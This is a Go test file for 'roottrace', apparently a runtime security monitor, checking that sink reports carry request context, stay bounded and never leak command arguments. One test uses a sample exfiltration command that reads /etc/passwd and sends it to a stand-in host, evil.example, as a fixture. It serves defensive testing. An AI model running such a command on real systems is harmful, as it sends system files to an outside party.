package roottrace

import (
	"os/exec"
	"strings"
	"testing"
)

// What is worth testing here is what a compromised process can do to the
// buffer, and what the report carries when it leaves. The reporting code runs
// inside somebody's request handler, so "never panics" is a property too.

func TestASinkReportCarriesTheRequestThatReachedIt(t *testing.T) {
	resetSecurityEvents()
	tx := &Transaction{name: "POST /api/v1/upload", traceID: "abc123"}
	tx.SetHTTP(HTTPInfo{Method: "POST", Path: "/api/v1/upload"})

	ReportSink(tx, SinkProcessSpawn, "/bin/sh")

	events := drainSecurityEvents()
	if len(events) != 1 {
		t.Fatalf("expected one buffered event, got %d", len(events))
	}
	got := events[0]
	if got.Kind != SinkProcessSpawn || got.Target != "/bin/sh" {
		t.Errorf("wrong sink recorded: %+v", got)
	}
	// Without these the finding is a fact with no actor.
	if got.TraceID != "abc123" {
		t.Errorf("trace id not carried: %q", got.TraceID)
	}
	if got.Method != "POST" || got.Path != "/api/v1/upload" {
		t.Errorf("request not carried: %s %s", got.Method, got.Path)
	}
	if got.ObservedAt == "" {
		t.Error("no observation time recorded")
	}
}

func TestAReportOutsideATransactionIsStillRecorded(t *testing.T) {
	// A spawn in a background job is worth less than one in a request, but it
	// is not worth nothing, and dropping it would hide the job entirely.
	resetSecurityEvents()
	ReportSink(nil, SinkDeserialization, "encoding/gob")

	events := drainSecurityEvents()
	if len(events) != 1 {
		t.Fatalf("expected one buffered event, got %d", len(events))
	}
	if events[0].TraceID != "" {
		t.Errorf("invented a trace id: %q", events[0].TraceID)
	}
}

func TestAnUnknownKindNeverReachesTheBuffer(t *testing.T) {
	// The server rejects the whole batch over one bad kind, so a typo here
	// would cost every honest event shipping alongside it.
	resetSecurityEvents()
	ReportSink(nil, "cpu_shift", "not-a-sink")     // derived, server-side only
	ReportSink(nil, "totally_made_up", "whatever") // not a kind at all

	if events := drainSecurityEvents(); len(events) != 0 {
		t.Fatalf("unknown kinds were buffered: %+v", events)
	}
}

func TestTheBufferIsBoundedUnderASustainedAttack(t *testing.T) {
	// A process being driven by an attacker produces these faster than any
	// flush interval; an unbounded buffer inside the victim is its own denial
	// of service.
	resetSecurityEvents()
	for i := 0; i < maxSecurityEvents*3; i++ {
		ReportSink(nil, SinkProcessSpawn, "/bin/sh")
	}

	events := drainSecurityEvents()
	if len(events) != maxSecurityEvents {
		t.Fatalf("buffer grew to %d, cap is %d", len(events), maxSecurityEvents)
	}
}

func TestAnOversizedTargetIsBounded(t *testing.T) {
	resetSecurityEvents()
	ReportSink(nil, SinkProcessSpawn, strings.Repeat("A", maxSinkTargetLength*4))

	events := drainSecurityEvents()
	if len(events) != 1 {
		t.Fatalf("expected one event, got %d", len(events))
	}
	if len(events[0].Target) != maxSinkTargetLength {
		t.Errorf("target not bounded: %d bytes", len(events[0].Target))
	}
}

func TestWrapCmdRecordsTheExecutableAndNotTheArguments(t *testing.T) {
	// An attacker's argv is the exfiltration. Recording it would move the
	// breach into RootTrace rather than report it.
	resetSecurityEvents()
	cmd := WrapCmd(nil, exec.Command("/bin/sh", "-c", "curl https://evil.example/$(cat /etc/passwd)"))
	if cmd == nil {
		t.Fatal("WrapCmd did not return the command")
	}

	events := drainSecurityEvents()
	if len(events) != 1 {
		t.Fatalf("expected one event, got %d", len(events))
	}
	if !strings.HasSuffix(events[0].Target, "/bin/sh") {
		t.Errorf("executable not recorded: %q", events[0].Target)
	}
	if strings.Contains(events[0].Target, "passwd") || strings.Contains(events[0].Target, "evil") {
		t.Errorf("arguments leaked into the report: %q", events[0].Target)
	}
}

func TestWrapCmdReturnsTheCommandUnchanged(t *testing.T) {
	resetSecurityEvents()
	original := exec.Command("/usr/bin/convert", "in.png", "out.png")
	if WrapCmd(nil, original) != original {
		t.Error("WrapCmd did not hand back the same command")
	}
	if WrapCmd(nil, nil) != nil {
		t.Error("a nil command did not come back nil")
	}
}

func TestRestoringAFailedBatchCannotExceedTheCap(t *testing.T) {
	// A server that keeps failing must not let the retry path do what the
	// cap exists to prevent.
	resetSecurityEvents()
	for i := 0; i < maxSecurityEvents; i++ {
		ReportSink(nil, SinkProcessSpawn, "/bin/sh")
	}
	restoreSecurityEvents(make([]securityEvent, maxSecurityEvents))

	if events := drainSecurityEvents(); len(events) != maxSecurityEvents {
		t.Fatalf("restore pushed the buffer to %d, cap is %d", len(events), maxSecurityEvents)
	}
}
